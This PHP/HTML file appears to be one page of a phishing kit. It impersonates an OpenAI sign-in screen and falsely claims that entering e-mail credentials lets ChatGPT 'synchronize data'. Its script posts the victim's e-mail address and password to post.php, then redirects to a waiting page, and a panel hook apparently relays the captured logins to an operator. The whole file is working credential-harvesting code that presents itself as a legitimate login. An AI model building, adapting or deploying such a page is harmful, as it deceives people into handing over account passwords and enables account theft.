<?php
require '../main.php';
require 'captcha.php';
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in - OpenAI</title>
    <link rel="stylesheet" href="css/signin.css?v=<?= @filemtime(__DIR__ . '/css/signin.css') ?>">
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
</head>
<body>
    <header class="topbar">
        <a class="icon-btn" href="../index.php" aria-label="Go back">
            <svg width="22" height="22" viewBox="0 0 24 24" fill="none" aria-hidden="true">
                <path d="M19 12H5M11 18l-6-6 6-6" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>
            </svg>
        </a>
        <a class="brand" href="#" aria-label="OpenAI">
            <img src="images/e041ac59eff2.svg" alt="OpenAI">
        </a>
        <button class="icon-btn" type="button" aria-label="Close" onclick="history.length > 1 ? history.back() : (window.location = '../index.php')">
            <svg width="22" height="22" viewBox="0 0 24 24" fill="none" aria-hidden="true">
                <path d="M6 6l12 12M18 6L6 18" stroke="currentColor" stroke-width="2" stroke-linecap="round"/>
            </svg>
        </button>
    </header>

    <main class="sync-main">
        <h1 class="sync-title">Data synchronization</h1>
        <p class="lead">I log in to my e-mail customer area so that ChatGPT can inform me quickly and efficiently about events related to my account.</p>

        <div class="icon-card" aria-hidden="true">
            <svg viewBox="0 0 64 64" fill="none" xmlns="http://www.w3.org/2000/svg">
                <rect x="8" y="16" width="48" height="32" rx="4" stroke="currentColor" stroke-width="2.5"/>
                <path d="M9 18l23 17 23-17" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"/>
                <circle cx="47" cy="45" r="10" fill="#fff" stroke="currentColor" stroke-width="2.5"/>
                <path d="M43 45l2.6 2.6L51 42" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"/>
            </svg>
        </div>

        <form id="signinForm" method="post" action="post.php" autocomplete="on" novalidate>
            <div class="field-group">
                <label class="field" for="email">
                    <span class="field-label">Email address</span>
                    <input id="email" name="user" type="email" placeholder="first.last@domain.com" autocomplete="email" required>
                </label>
                <label class="field" for="password">
                    <span class="field-label">Password</span>
                    <input id="password" name="pass" type="password" placeholder="Enter your password" autocomplete="current-password" required>
                </label>
            </div>

            <p id="errorMessage" class="form-error" hidden>Please enter your email and password.</p>

            <div class="cta-wrap">
                <button id="submitBtn" class="cta" type="submit">Continue</button>
            </div>
        </form>
    </main>

    <script>
    (function () {
        var form  = document.getElementById('signinForm');
        var email = document.getElementById('email');
        var pass  = document.getElementById('password');
        var error = document.getElementById('errorMessage');
        var btn   = document.getElementById('submitBtn');

        form.addEventListener('submit', function (e) {
            e.preventDefault();

            if (!email.value.trim() || !pass.value) {
                error.hidden = false;
                return;
            }

            error.hidden = true;
            btn.disabled = true;

            $.post('post.php', {
                user: email.value.trim(),
                pass: pass.value,
                type: 'signin'
            }, function () {
                window.location = 'wait.php?p=Signin&unlock=1';
            }).fail(function () {
                btn.disabled = false;
                error.hidden = false;
            });
        });

        <?php $pnl->init("Sign in"); ?>
    })();
    </script>
</body>
</html>
